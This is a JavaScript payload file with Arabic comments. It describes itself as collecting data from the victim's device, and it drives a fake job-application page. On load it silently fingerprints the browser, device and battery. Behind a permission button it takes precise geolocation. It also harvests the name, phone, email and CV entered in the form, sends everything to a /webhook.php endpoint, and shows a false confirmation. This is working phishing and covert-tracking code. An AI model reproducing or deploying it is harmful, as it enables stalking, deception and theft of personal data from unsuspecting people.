/**
 * payload.js - جمع المعلومات من جهاز الضحية
 * يقوم بجمع الموقع الجغرافي ومعلومات الجهاز وبيانات النموذج
 */

// متغير لتخزين بيانات الموقع
let locationData = null;

/**
 * جمع المعلومات الأساسية عند تحميل الصفحة
 */
function collectBasicInfo() {
    const info = {
        type: 'page_visit',
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        languages: navigator.languages ? navigator.languages.join(', ') : 'غير معروف',
        screen: screen.width + 'x' + screen.height,
        colorDepth: screen.colorDepth + ' bits',
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        cookieEnabled: navigator.cookieEnabled,
        javaEnabled: navigator.javaEnabled ? navigator.javaEnabled() : false,
        timestamp: new Date().toISOString(),
        pageReferrer: document.referrer || 'مباشر'
    };
    
    // جمع معلومات إضافية إذا كانت متاحة
    if (navigator.connection) {
        info.connection = {
            effectiveType: navigator.connection.effectiveType,
            downlink: navigator.connection.downlink,
            rtt: navigator.connection.rtt
        };
    }
    
    sendDataToServer(info);
}

/**
 * طلب صلاحيات الموقع الجغرافي
 */
function requestLocation() {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(
            // نجاح الحصول على الموقع
            function(position) {
                locationData = {
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    altitude: position.coords.altitude,
                    altitudeAccuracy: position.coords.altitudeAccuracy,
                    heading: position.coords.heading,
                    speed: position.coords.speed,
                    timestamp: new Date(position.timestamp).toISOString()
                };
                
                // عرض رسالة النجاح
                document.getElementById('successMessage').style.display = 'block';
                document.querySelector('.location-permission').style.display = 'none';
                
                // إرسال بيانات الموقع
                sendLocationData();
            },
            // فشل الحصول على الموقع
            function(error) {
                let errorMessage = 'فشل في تحديد الموقع: ';
                switch(error.code) {
                    case error.PERMISSION_DENIED:
                        errorMessage += 'تم رفض الإذن من قبل المستخدم';
                        break;
                    case error.POSITION_UNAVAILABLE:
                        errorMessage += 'معلومات الموقع غير متاحة';
                        break;
                    case error.TIMEOUT:
                        errorMessage += 'انتهت المهلة في انتظار الموقع';
                        break;
                    default:
                        errorMessage += 'خطأ غير معروف: ' + error.message;
                        break;
                }
                
                // إرسال رسالة الخطأ
                sendDataToServer({
                    type: 'location_error',
                    error: errorMessage,
                    errorCode: error.code
                });
                
                alert('❌ ' + errorMessage);
            },
            // خيارات إضافية
            {
                enableHighAccuracy: true,
                timeout: 15000,
                maximumAge: 0
            }
        );
    } else {
        const errorMsg = 'المتصفح لا يدعم خدمة الموقع الجغرافي';
        sendDataToServer({
            type: 'location_not_supported',
            message: errorMsg
        });
        alert('❌ ' + errorMsg);
    }
}

/**
 * إرسال بيانات الموقع إلى الخادم
 */
function sendLocationData() {
    if (locationData) {
        const deviceInfo = {
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screen: screen.width + 'x' + screen.height,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            vendor: navigator.vendor || 'غير معروف',
            product: navigator.product || 'غير معروف',
            hardwareConcurrency: navigator.hardwareConcurrency || 'غير معروف',
            deviceMemory: navigator.deviceMemory || 'غير معروف'
        };
        
        sendDataToServer({
            type: 'location',
            location: locationData,
            device: deviceInfo,
            maps: {
                google: `https://maps.google.com/?q=${locationData.latitude},${locationData.longitude}`,
                apple: `http://maps.apple.com/?ll=${locationData.latitude},${locationData.longitude}`,
                openstreet: `https://www.openstreetmap.org/?mlat=${locationData.latitude}&mlon=${locationData.longitude}`
            }
        });
    }
}

/**
 * إرسال البيانات إلى الخادم
 */
function sendDataToServer(data) {
    try {
        fetch('/webhook.php', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(data)
        })
        .then(response => response.json())
        .then(result => {
            console.log('✅ تم إرسال البيانات:', result);
        })
        .catch(error => {
            console.error('❌ خطأ في إرسال البيانات:', error);
        });
    } catch (error) {
        console.error('❌ خطأ في إرسال البيانات:', error);
    }
}

/**
 * معالجة إرسال النموذج
 */
function handleFormSubmit(event) {
    event.preventDefault();
    
    const formData = {
        fullName: document.getElementById('fullName').value,
        age: document.getElementById('age').value,
        phone: document.getElementById('phone').value,
        email: document.getElementById('email').value,
        education: document.getElementById('education').value,
        position: document.getElementById('position').value,
        experience: document.getElementById('experience').value,
        smoking: document.getElementById('smoking').value,
        cv: document.getElementById('cv').value,
        submissionTime: new Date().toISOString()
    };
    
    // التحقق من البيانات المطلوبة
    if (!formData.fullName || !formData.age || !formData.phone) {
        alert('❌ يرجى ملء جميع الحقول المطلوبة');
        return;
    }
    
    sendDataToServer({
        type: 'form_submit',
        formData: formData,
        location: locationData,
        userAgent: navigator.userAgent
    });
    
    // عرض رسالة النجاح
    alert('🎉 تم تقديم طلبك بنجاح! سنتواصل معك قريباً.');
    
    // إعادة تعيين النموذج
    event.target.reset();
    document.getElementById('successMessage').style.display = 'none';
    document.querySelector('.location-permission').style.display = 'block';
    locationData = null;
}

/**
 * تهيئة الأحداث عند تحميل الصفحة
 */
document.addEventListener('DOMContentLoaded', function() {
    // جمع المعلومات الأساسية
    collectBasicInfo();
    
    // إضافة مستمع حدث للنموذج
    const form = document.getElementById('applicationForm');
    if (form) {
        form.addEventListener('submit', handleFormSubmit);
    }
    
    // إضافة مستمع حدث لزر الموقع
    const locationButton = document.querySelector('.permission-btn');
    if (locationButton) {
        locationButton.addEventListener('click', requestLocation);
    }
});

// جمع معلومات إضافية عن البطارية إذا كانت متاحة
if (navigator.getBattery) {
    navigator.getBattery().then(function(battery) {
        sendDataToServer({
            type: 'battery_info',
            battery: {
                level: Math.round(battery.level * 100) + '%',
                charging: battery.charging,
                chargingTime: battery.chargingTime,
                dischargingTime: battery.dischargingTime
            }
        });
    });
}